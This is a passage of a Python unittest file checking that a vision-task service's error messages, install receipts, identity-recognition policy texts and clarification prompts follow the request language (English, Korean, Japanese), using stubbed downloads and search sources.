                                  ({"id": "gone.id"}, KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.11"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.12"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.13"]),
                                  ({"id": "text.source_clip", "params": {"text": {"$msg": {"id": "onnx.ops_not_allowed"}}, "n": 600}}, KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.14"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.15"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.16"]),
                                  ({"id": "text.source_clip", "params": {"text": "", "n": 600}}, KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.17"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.18"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.19"])):        # a message that renders to empty text — the child's text
            onnx_det.subprocess.run = lambda *a, **k: Done(json.dumps({"ok": False, "code": "onnx_not_allowed", "message": msg, "msg": sent}))
            try:
                with self.assertRaises(onnx_det.OnnxError) as cm:
                    onnx_det.check_file(str(self.root / "x.onnx"))
            finally:
                onnx_det.subprocess.run = real_run
            self.assertEqual((cm.exception.message, i18n.text_of(cm.exception.msg or cm.exception.message, "en")), (ko, en), (sent, msg))
        from tasks import device
        real_reid = device.reid_model
        device.reid_model = lambda: {"sha256_ok": True, "package": False}                  # the downloaded file is there but onnxruntime is not — no download, guidance only
        try:
            notes = [self.in_lang(lg, lambda: self.svc.setup_prepare({"item": "person_reid", "consent": {"download": True}}))["prepared"]["note"] for lg in ("ko", "en")]
        finally:
            device.reid_model = real_reid
        self.assertEqual(notes, [KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.20"],
                                 "It cannot be used yet because onnxruntime is missing — the installer (install_ocr.sh) prepares it along with the model."])
        from tasks import downloads, setup
        real = downloads.hf_snapshot

        def fails(*a, **k):
            raise downloads.DownloadError(i18n.Msg("download.failed", error="HTTP 503"))
        downloads.hf_snapshot = fails                                                       # the download-failure sentence is passed on as is as the install-preparation error (nothing is downloaded)
        try:
            item = next(iter(setup.DOWNLOADS))
            self.assertEqual(self.error("en", lambda: self.svc.setup_prepare({"item": item, "consent": {"download": True}}))[:2], ("download_failed", "The download failed: HTTP 503"))
            self.assertEqual(self.error("ko", lambda: self.svc.setup_prepare({"item": item, "consent": {"download": True}}))[1], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.21"])
        finally:
            downloads.hf_snapshot = real

    def test_installed_models_and_the_install_receipt_follow_the_request_language(self):
        good = self.model("receipt.onnx", meta={"license": "MIT License https://opensource.org/licenses/MIT"})
        cid = "cmd_i18n_lib_" + "a" * 20
        body = {"path": good, "concept": "dent", "command_id": cid}
        en = self.in_lang("en", lambda: self.svc.install_extra_model(body))
        d = en["detector"]
        self.assertEqual((d["label_map_basis"], d["quality"]), ("taken from the model's class names", "Not measured — check it with a test run"))
        self.assertEqual(en["command"]["receipt"]["detector"]["label_map_basis"], "taken from the model's class names")
        le = d["license_entry"]                                                                 # license entries (obligation · basis descriptions) are in the requested language too
        self.assertEqual((le["license"], le["evidence"][0]["url"]), ("mit", "https://opensource.org/licenses/MIT"))
        self.assertFalse(HANGUL.search(json.dumps([le["obligations"], le["evidence"][0]["description"]], ensure_ascii=False)), le)
        self.assertEqual(self.in_lang("en", lambda: self.svc.install_extra_model(body))["detector"]["quality"], "Not measured — check it with a test run")   # resent in English: English
        rec = json.loads(self.svc.store.command_path(cid).read_text(encoding="utf-8"))
        self.assertEqual((rec["receipt"]["detector"]["label_map_basis"], rec["receipt"]["detector"]["quality"]), (KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.1"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.2"]))   # the record is source text
        self.assertIn("receipt_msgs", rec)
        again = self.in_lang("ko", lambda: self.svc.install_extra_model(body))                 # the same command resent in Korean comes back in Korean
        self.assertEqual((again["replayed"], again["detector"]["label_map_basis"]), (True, KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.3"]))
        self.assertEqual(self.in_lang("en", lambda: self.svc.get_command(cid))["command"]["receipt"]["detector"]["quality"], "Not measured — check it with a test run")
        listed = {lang: self.in_lang(lang, self.svc.extra_models)["detectors"] for lang in ("ko", "en", "ja")}
        mine = {lang: next(x for x in rows if x["name"] == "receipt.onnx") for lang, rows in listed.items()}
        self.assertEqual([mine[lg]["label_map_basis"] for lg in ("ko", "en", "ja")], [KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.4"]] + ["taken from the model's class names"] * 2)
        reg = json.loads(Path(os.environ["EFANTAS_EXTRA_MODELS"]).read_text(encoding="utf-8"))
        self.assertEqual(next(r for r in reg["detectors"] if r["name"] == "receipt.onnx")["label_map_basis"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.5"])   # the registry is source text
        self.assertNotIn("$msg", json.dumps(listed))
        self.assertTrue(HANGUL.search(json.dumps(mine["ko"]["license_entry"], ensure_ascii=False)))
        plain = self.in_lang("en", lambda: self.svc.install_extra_model({"path": self.model("plain.onnx", meta={"license": "MIT License"}), "concept": "crack"}))   # also without command_id
        self.assertEqual(plain["detector"]["label_map_basis"], "taken from the model's class names")
        from tasks.test_onnx_det import make_model, raw_out
        odd = make_model(self.root / "odd.onnx", raw_out([(32, 32, 20, 10, 0, 0.9)], 1), names=["$msg"], meta={"license": "MIT License"})   # a class named '$msg' — the receipt's side field is not lost
        ocid = "cmd_i18n_lib_" + "o" * 20
        self.in_lang("en", lambda: self.svc.install_extra_model({"path": odd, "concept": "pothole", "command_id": ocid}))
        oget = self.in_lang("en", lambda: self.svc.get_command(ocid))["command"]["receipt"]["detector"]
        self.assertEqual((oget["label_map"], oget["quality"]), ({"$msg": "pothole"}, "Not measured — check it with a test run"))
        self.assertTrue(oget["label_map_basis"].startswith("a guess — the model has only one class"), oget["label_map_basis"])
        rec["receipt_msgs"] = {"detector": {"label_map_basis": {"$msg": {"id": "gone.id"}}}}       # an old record whose id vanished — the kept source text as is
        self.svc.store.put_command(cid, rec)
        self.assertEqual(self.in_lang("en", lambda: self.svc.get_command(cid))["command"]["receipt"]["detector"]["label_map_basis"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_installed_models_and_the_install_receipt_follow_the_request_language.6"])

    def test_a_changed_format_is_refused_in_the_request_language(self):
        """If the install request's expected_format (the format on the card the user saw) differs from the current revision: format_changed — the value passes through the service unchanged (not converted to text),
        and the failure kept in the command record is rendered in that request's language on resend or lookup"""
        import types
        import huggingface_hub
        from tasks import downloads
        calls = []

        class Api:
            def model_info(self, hf_id, files_metadata=True):
                calls.append(hf_id)
                return types.SimpleNamespace(siblings=[types.SimpleNamespace(rfilename="model.onnx", size=1000)], tags=["license:mit"], sha="b" * 40,
                                             downloads=1, last_modified=None, library_name=None)

        def no_download(*a, **kw):                                      # this test does not go to download — if it did, it would fail with download_failed
            raise RuntimeError("no download in this test")
        old = (huggingface_hub.HfApi, downloads.hf_snapshot)
        huggingface_hub.HfApi, downloads.hf_snapshot = Api, no_download
        try:
            body = {"card_id": "hf:someone/flip", "concept": "pothole", "label_map": {"pothole": "pothole"}, "consent": {"download": True}, "expected_format": "safetensors"}
            want = {"format": "onnx", "revision": "b" * 40, "expected_format": "safetensors"}
            texts = {"en": "The repository changed after the search and its current revision is an ONNX model, not a transformers (safetensors) model — search again.",
                     "ko": KO["ModelLibrarySentencesFollowTheRequestLanguage.test_a_changed_format_is_refused_in_the_request_language.1"]}
            for lang in ("en", "ko"):
                self.assertEqual(self.error(lang, lambda: self.svc.install_extra_model(body)), ("format_changed", texts[lang], want))
            cid = "cmd_i18n_lib_" + "f" * 20
            code, text, det = self.error("en", lambda: self.svc.install_extra_model({**body, "command_id": cid}))
            self.assertEqual((code, text, {k: det[k] for k in want}), ("format_changed", texts["en"], want))
            code, text, det = self.error("ko", lambda: self.svc.install_extra_model({**body, "command_id": cid}))   # again with the same id — the same failure in this request's language
            self.assertEqual((code, text, {k: det[k] for k in want}, det["command"]["state"]), ("format_changed", texts["ko"], want, "failed"))
            got = self.in_lang("en", lambda: self.svc.get_command(cid))["command"]["error"]
            self.assertEqual((got["code"], got["message"], got["status"], got["details"]), ("format_changed", texts["en"], 409, want))
            n = len(calls)
            for bad in (123, "ONNX", True, ["onnx"], "", 0, False, []):                      # not converted to text and not filtered by truthiness — 400 before calling the hub
                self.assertEqual(self.error("en", lambda: self.svc.install_extra_model({**body, "expected_format": bad}))[:2],
                                 ("bad_request", "expected_format must be the candidate's format value (onnx or safetensors)."), bad)
            self.assertEqual(len(calls), n)
            from tasks import model_library as ml
            lib = self.in_lang("en", self.svc.capabilities)["model_library"]          # the English capability list text is pinned too
            self.assertIn("expected_format? (the candidate's format, verbatim: onnx | safetensors)", lib["how"])
            errs = {f["format"]: f["errors"] for f in lib["formats"]}
            self.assertEqual(errs["onnx"][-1], "format_changed(409 — the repository's current revision has a different format from expected_format, or, without "
                                               "expected_format, an ONNX file was named but the current revision is not ONNX; details {format, revision, expected_format?}; search again)")
            self.assertEqual(errs["safetensors"][-1], errs["onnx"][-1])
            self.assertEqual(tuple(f["format"] for f in lib["formats"]), ml.INSTALL_FORMATS)   # the capability list formats = the accepted expected_format values
        finally:
            huggingface_hub.HfApi, downloads.hf_snapshot = old


class IdentitySentencesFollowTheRequestLanguage(unittest.TestCase):
    """General sentences of identity recognition · internet collection (settings errors · the policy description in the status · the model's training data · search source descriptions · candidate cautions · URL checks · per-source errors) are in the request language.
    Terms · consent text (identity_terms, the consent-required error when turning on) belong to the procedure for the English original of the terms, so they are not translated here. No switch is turned on (rejected requests only)."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_ident_"))
        cls.svc = TaskService(root=cls.root / "svc", server_instance_id="srv_i18n_ident")

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    @staticmethod
    def in_lang(lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def refused(self, lang, body):
        from tasks.service import ServiceError
        with self.assertRaises(ServiceError) as cm:
            self.in_lang(lang, lambda: self.svc.identity_settings(body))
        return cm.exception.code, self.in_lang(lang, cm.exception.text)

    def test_settings_errors_follow_the_request_language(self):
        from tasks.identity import IdentityError
        with self.assertRaises(IdentityError) as cm:                                          # the service filters out unknown keys first — this is the error you get when calling the store directly
            self.svc.identity.set_settings({"bogus": 1})
        self.assertEqual((cm.exception.msg.text("en"), cm.exception.message), ("Unknown settings: ['bogus']", KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.1"]))
        cases = (({"retention_days": 999}, "bad_request", "The retention period must be 1 to 365 days.", KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.2"]),
                 ({"blur_target": "x"}, "bad_request", "blur_target must be true or false.", KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.3"]),
                 ({"realtime_enabled": "yes"}, "bad_request", "realtime_enabled must be true or false.", KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.4"]),
                 ({"realtime_enabled": True}, "policy_identity_disabled",                       # rejected because identity recognition is off (nothing is turned on)
                  "Live identification and internet collection can be turned on only while person identification is on.",
                  KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.5"]))
        for body, code, en, ko in cases:
            self.assertEqual(self.refused("en", body), (code, en))
            self.assertEqual(self.refused("ko", body), (code, ko))
        self.assertFalse(self.svc.identity.settings()["enabled"])
        body = {"retention_days": 30, "command_id": "cmd_i18n_ident_" + "r" * 16}                  # a setting that is not a switch — resending the same command also gives the status sentences in that request's language
        first = self.in_lang("en", lambda: self.svc.identity_settings(body))
        again = self.in_lang("en", lambda: self.svc.identity_settings(body))
        self.assertEqual((again["replayed"], first["identity"]["policy"][:46], again["identity"]["policy"][:46]),
                         (True, "Identification of real people is off by defaul", "Identification of real people is off by defaul"))
        self.assertTrue(self.in_lang("ko", lambda: self.svc.identity_settings(body))["identity"]["policy"].startswith(KO["IdentitySentencesFollowTheRequestLanguage.test_settings_errors_follow_the_request_language.6"]))

    def test_status_and_collection_guides_follow_the_request_language(self):
        ko = self.in_lang("ko", self.svc.identity_status)["identity"]
        en = self.in_lang("en", self.svc.identity_status)["identity"]
        self.assertTrue(ko["policy"].startswith(KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.1"]) and ko["policy"].endswith(KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.2"]))
        self.assertTrue(en["policy"].startswith("Identification of real people is off by default."), en["policy"])
        self.assertTrue(en["policy"].endswith("do not disadvantage anyone on the basis of the result alone.") and "personally checks and picks" in en["policy"], en["policy"])   # the user's obligation (imperative) · 'directly'
        self.assertEqual([ko["models"][k]["training_data"] for k in ("detector", "recognizer")], [KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.3"], KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.4"]])
        self.assertFalse(HANGUL.search(json.dumps([en["policy"], en["models"]["detector"]["training_data"], en["models"]["recognizer"]["training_data"]], ensure_ascii=False)))
        info_en, info_ko = self.in_lang("en", self.svc.identity_collect_info), self.in_lang("ko", self.svc.identity_collect_info)
        texts = lambda d: [d["policy"], *[p["note"] for p in d["providers"]], *[p["needs"] for p in d["providers"] if p["needs"]], d["providers"][-1]["name"],
                           *[x["name"] for x in d["not_included"]], *[x["why"] for x in d["not_included"]]]
        self.assertEqual([bool(HANGUL.search(t)) for t in texts(info_en)], [False] * len(texts(info_en)), texts(info_en))
        self.assertIn("personally looks at and picks", info_en["policy"])
        self.assertEqual(info_en["not_included"][5]["why"], "We do not build features that find out who an unknown person is")   # so it reads as a commitment
        self.assertEqual((info_ko["providers"][-1]["name"], info_ko["not_included"][2]["name"], info_ko["not_included"][5]["why"]),
                         (KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.5"], KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.6"], KO["IdentitySentencesFollowTheRequestLanguage.test_status_and_collection_guides_follow_the_request_language.7"]))
        self.assertNotIn("$msg", json.dumps([info_en, en]))
        for lang in ("ko", "en", "ja"):                                                        # the whole capability list goes out as JSON (the policy description in the identity field — found by the sample-mode test)
            caps = self.in_lang(lang, self.svc.capabilities)
            json.dumps(caps)
            self.assertEqual(caps["identity"]["policy"], (ko if lang == "ko" else en)["policy"], lang)

    def test_candidates_note_and_provider_errors_follow_the_request_language(self):
        from tasks import identity_collect as C
        from tasks.identity import IdentityError
        m = {"collection_id": "col_x", "query": "q", "providers": ["openverse"], "state": "ready", "created_at": "t", "expires_at": "t",
             "progress": {"openverse": {"found": 0, "fetched": 0, "with_face": 0, "error": None}}, "candidates": []}
        e = IdentityError("source_needs_key", i18n.Msg("collect.error.brave_key_missing"), 409)
        i18n.keep(m, "progress.openverse.error", i18n.clip(i18n.joined([f"{e.code}: ", e.msg or e.message], ""), 200), cut=200)   # exactly the form the collector writes
        stored = json.loads(json.dumps(m))
        self.assertEqual(stored["progress"]["openverse"]["error"], KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.1"])   # the record is source text
        en = self.in_lang("en", lambda: i18n.resolve(C.Collector.public(stored)))
        ko = self.in_lang("ko", lambda: i18n.resolve(C.Collector.public(stored)))
        self.assertEqual((en["progress"]["openverse"]["error"], ko["progress"]["openverse"]["error"]),
                         ("source_needs_key: BRAVE_SEARCH_API_KEY is not set.", KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.2"]))
        self.assertTrue(en["note"].startswith("Candidates are not references yet.") and ko["note"].startswith(KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.3"]))
        self.assertNotIn(i18n.SIDE, json.dumps(en))
        real = C.SEARCHERS["openverse"]

        def no_key(q, n):                                                                     # a fake search source — does not go outside, only raises an error
            raise IdentityError("source_needs_key", i18n.Msg("collect.error.brave_key_missing"), 409)
        C.SEARCHERS["openverse"] = no_key
        run = {"collection_id": "col_0123456789ab", "query": "q", "providers": ["openverse"], "state": "running", "created_at": "t", "expires_at": "t", "progress": {}, "candidates": []}
        self.svc.collector._cdir("col_0123456789ab").mkdir(parents=True, exist_ok=True)              # the folder created when collection starts (inside the temporary root)
        self.svc.collector._check = lambda cid: None                                         # this test does not turn on the switch — the stop check is covered by test_tasks
        try:
            try:
                self.svc.collector._collect(run)                                              # after recording the search source errors, it stops for lack of a face model (no model is downloaded)
            except IdentityError:
                pass
        finally:
            C.SEARCHERS["openverse"] = real
        self.assertEqual(run["progress"]["openverse"]["error"], KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.4"])
        self.assertEqual(self.in_lang("en", lambda: i18n.resolve(C.Collector.public(json.loads(json.dumps(run)))))["progress"]["openverse"]["error"],
                         "source_needs_key: BRAVE_SEARCH_API_KEY is not set.")
        run.update(state="ready", expires_at="2999-01-01T00:00:00Z")                          # lookup · list (the collection record as is) are in the requested language too
        self.svc.collector._save(run)
        got = self.in_lang("en", lambda: self.svc.identity_collection("col_0123456789ab"))["collection"]
        listed = self.in_lang("en", self.svc.identity_collections)["collections"]
        self.assertEqual((got["progress"]["openverse"]["error"], got["note"][:31], [x["note"][:31] for x in listed if x["collection_id"] == "col_0123456789ab"]),
                         ("source_needs_key: BRAVE_SEARCH_API_KEY is not set.", "Candidates are not references y", ["Candidates are not references y"]))
        self.assertNotIn(i18n.SIDE, json.dumps([got, listed]))
        self.assertEqual(self.in_lang("ko", lambda: self.svc.identity_collection("col_0123456789ab"))["collection"]["progress"]["openverse"]["error"],
                         KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.5"])
        run.update(state="running", progress={}, providers=["openverse", "commons"])          # the whole collection fails (no face model) — that text too is source text in the record, and the requested language on lookup
        self.svc.collector._save(run)
        real_commons, real_fetch, real_engine = C.SEARCHERS["commons"], C._fetch, self.svc.identity.engine

        def one_hit(q, n):                                                                   # one result — stops while looking for the face model before downloading
            return [{"provider": "commons", "image_url": "http://192.0.2.1/x.jpg", "thumb_url": "http://192.0.2.1/x.jpg", "page_url": None, "title": "", "license": None, "creator": None}]

        def no_fetch(url):
            raise AssertionError("fetch must not run")

        def no_models():
            raise IdentityError("model_artifact_missing", i18n.Msg("identity.error.models_missing"), 409)
        C.SEARCHERS["openverse"], C.SEARCHERS["commons"], C._fetch, self.svc.identity.engine = no_key, one_hit, no_fetch, no_models
        try:
            self.svc.collector._run("col_0123456789ab")
        finally:
            C.SEARCHERS["openverse"], C.SEARCHERS["commons"], C._fetch = real, real_commons, real_fetch
            self.svc.identity.engine = real_engine
        disk = self.svc.collector._meta("col_0123456789ab")
        self.assertEqual((disk["state"], disk["error"]), ("failed", {"code": "model_artifact_missing", "message": KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.6"]}))
        failed = self.in_lang("en", lambda: self.svc.identity_collection("col_0123456789ab"))["collection"]
        self.assertEqual((failed["error"]["message"], failed["progress"]["openverse"]["error"]),
                         ("The face model files are missing or their content differs — install the face models.", "source_needs_key: BRAVE_SEARCH_API_KEY is not set."))
        self.assertEqual(self.in_lang("ko", lambda: self.svc.identity_collection("col_0123456789ab"))["collection"]["error"], disk["error"])
        notes = [self.in_lang(lg, self.svc.identity_audit)["note"] for lg in ("ko", "en")]
        self.assertTrue(notes[0].startswith(KO["IdentitySentencesFollowTheRequestLanguage.test_candidates_note_and_provider_errors_follow_the_request_language.7"]) and notes[1].startswith("The audit log cannot be turned off"), notes)
        for url, code, en_text in (("ftp://1.2.3.4/a.jpg", "url_not_allowed", "Only public http or https addresses are accepted."),
                                   ("http://1.2.3.4:8080/a.jpg", "url_not_allowed", "Only addresses on the default ports (80, 443) are accepted."),
                                   ("http://127.0.0.1/a.jpg", "url_not_allowed", "Addresses on this PC or the internal network are not accepted.")):   # only addresses that need no name resolution
            with self.assertRaises(IdentityError) as cm:
                C._safe_url(url)
            self.assertEqual((cm.exception.code, cm.exception.msg.text("en")), (code, en_text))


class InterpretationSentencesFollowTheRequestLanguage(unittest.TestCase):
    """Sentences the server writes during interpretation · clarification (clarifying questions · choice labels · warnings · reasons · corrections · failure details) are in the request language — the Korean is the original text as is.
    The text sent to the LLM is the same whatever the language. A clarification carries an id (clarification_id) and choices (choices[{option_id, label}]) — choosing by id attaches the stored source-language meaning."""
    J = staticmethod(json.dumps)

    def setUp(self):
        import cv2
        import numpy as np
        from tasks.service import TaskService
        self.root = Path(tempfile.mkdtemp(prefix="i18n_interp9_"))
        p = self.root / "gray.png"
        cv2.imwrite(str(p), np.full((48, 64, 3), 127, np.uint8))
        self.answers, self.calls = [], []

        def fake(messages):
            self.calls.append(messages)
            return self.answers.pop(0), "fake-model"
        self.svc = TaskService(root=self.root / "svc", server_instance_id="srv_i18n_interp9", interpreter=fake)
        self.inp = self.svc.register_path(str(p))

    def tearDown(self):
        import shutil
        shutil.rmtree(self.root, ignore_errors=True)

    def ask(self, lang, text, answers, **kw):
        from tasks.service import ServiceError
        self.calls.clear()
        self.answers[:] = list(answers)
        tok = i18n.use(lang)
        try:
            out, status = self.svc.interpret(text, self.inp["input_id"], **kw)
            json.dumps(out)                                                                  # no message objects are left in the response
            return out, status, [m for m in self.calls]
        except ServiceError as e:
            return {"error": e.code, "status": e.status, "message": e.text(), "details": i18n.resolve(e.details)}, e.status, list(self.calls)
        finally:
            i18n.reset(tok)

    BOTH = {"action": "count", "roles": [{"role_id": "bike", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.1"]}, {"role_id": "moto", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.2"]}], "conditions": [],
            "aggregate": {"kind": "count", "of": "bike", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "bike"}}
    MOTO = {"action": "count", "roles": [{"role_id": "moto", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.3"]}], "conditions": [],
            "aggregate": {"kind": "count", "of": "moto", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "moto"}}

    def test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices(self):
        import re
        ko, _, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.1"], [self.J({"kind": "task", "task": self.BOTH})])
        en, status, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.2"], [self.J({"kind": "task", "task": self.BOTH})])
        c, k = en["clarification"], ko["clarification"]
        self.assertEqual((status, en["readiness"]["reasons"][0]["code"], c["origin"], c["reason"]), (200, "inexpressible_request", "server", "unused_role"))   # the old codes are unchanged
        self.assertTrue(c["question"].startswith(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.3"]), c["question"])
        self.assertEqual(k["question"], KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.4"])
        self.assertEqual((c["options"], k["options"]), ([KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.5"], KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.6"]],) * 2)            # the old field keeps the source text to send back as is
        self.assertEqual([x["label"] for x in c["choices"]], [KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.7"], KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.8"]])
        self.assertEqual([x["label"] for x in k["choices"]], k["options"])
        self.assertEqual((c["clarification_id"], [x["option_id"] for x in c["choices"]]), (k["clarification_id"], [x["option_id"] for x in k["choices"]]))   # ids independent of the language
        self.assertTrue(re.fullmatch(r"clar_[0-9a-f]{24}", c["clarification_id"]) and all(re.fullmatch(r"opt_[0-9a-f]{12}", x["option_id"]) for x in c["choices"]))
        self.assertFalse(HANGUL.search(en["readiness"]["reasons"][0]["message"].replace(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.9"], "").replace(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.10"], "")))
        saved = json.loads((self.svc.store.root / "clarifications" / f"{c['clarification_id']}.json").read_text(encoding="utf-8"))
        self.assertNotIn(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_clarifications_are_written_in_the_request_language_with_ids_and_choices.11"], json.dumps(saved, ensure_ascii=False))           # the request text is not kept (fingerprint only)

    def test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave(self):
        text = KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.1"]
        first, _, _ = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        c = first["clarification"]
        self.assertEqual((c["origin"], c["reason"], c["options"], [x["label"] for x in c["choices"]]),
                         ("server", "interpretation_incomplete", [KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.2"]], [KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.3"]]))
        self.assertTrue(c["question"].startswith(KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.4"]), c["question"])
        self.assertEqual(first["readiness"]["reasons"][0]["message"], KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.5"])
        legacy, s1, calls_legacy = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, reply=c["options"][0])
        by_id, s2, calls_id = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2,
                                       clarification_id=c["clarification_id"], option_id=c["choices"][0]["option_id"])
        self.assertEqual((s1, s2, calls_id), (201, 201, calls_legacy))                                  # the interpreter input is identical down to the byte
        self.assertEqual((by_id["task"]["request"], by_id["task_sha256"] != legacy["task_sha256"]), (legacy["task"]["request"], True))   # the same request text (the id differs per task)
        self.assertEqual(by_id["interpretation"]["reply"], {"text": KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.6"], "clarification_id": c["clarification_id"],
                                                            "option_id": c["choices"][0]["option_id"], "label": KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.7"]})
        self.assertEqual(legacy["interpretation"]["reply"], {"text": KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.8"]})
        self.assertEqual([w["message"] for w in legacy["interpretation"]["warnings"]], [KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.9"]])
        echo, _, calls_echo = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, clarification_id=c["clarification_id"],
                                       option_id=c["choices"][0]["option_id"], reply=KO["InterpretationSentencesFollowTheRequestLanguage.test_choosing_by_id_gives_the_model_exactly_what_the_old_reply_gave.10"])   # restating the label is not an addition
        self.assertEqual(calls_echo, calls_legacy)

    def test_bad_or_stale_choices_are_refused_by_code(self):
        text = KO["InterpretationSentencesFollowTheRequestLanguage.test_bad_or_stale_choices_are_refused_by_code.1"]
        first, _, _ = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        cid, oid = first["clarification"]["clarification_id"], first["clarification"]["choices"][0]["option_id"]
        cases = (({"option_id": oid}, "clarification_id_required", 400), ({"clarification_id": "clar_x", "option_id": oid}, "clarification_id_invalid", 400),
                 ({"clarification_id": cid, "option_id": "opt_bad"}, "option_id_invalid", 400), ({"clarification_id": cid}, "clarification_answer_required", 400),
                 ({"clarification_id": "clar_" + "0" * 24, "option_id": oid}, "clarification_not_found", 404),
                 ({"clarification_id": cid, "option_id": "opt_" + "0" * 12}, "clarification_option_not_found", 400),
                 ({"clarification_id": cid, "option_id": oid, "reply": "x" * 600}, "reply_too_long", 400),
                 ({"clarification_id": cid + "\n", "option_id": oid}, "clarification_id_invalid", 400), ({"clarification_id": cid, "option_id": oid + "\n"}, "option_id_invalid", 400))
        for kw, code, status in cases:
            out, st, calls = self.ask("en", text, [], **kw)
            self.assertEqual((out.get("error"), st, calls), (code, status, []), kw)                       # rejected before calling the interpreter
            self.assertFalse(HANGUL.search(out["message"]), out["message"])
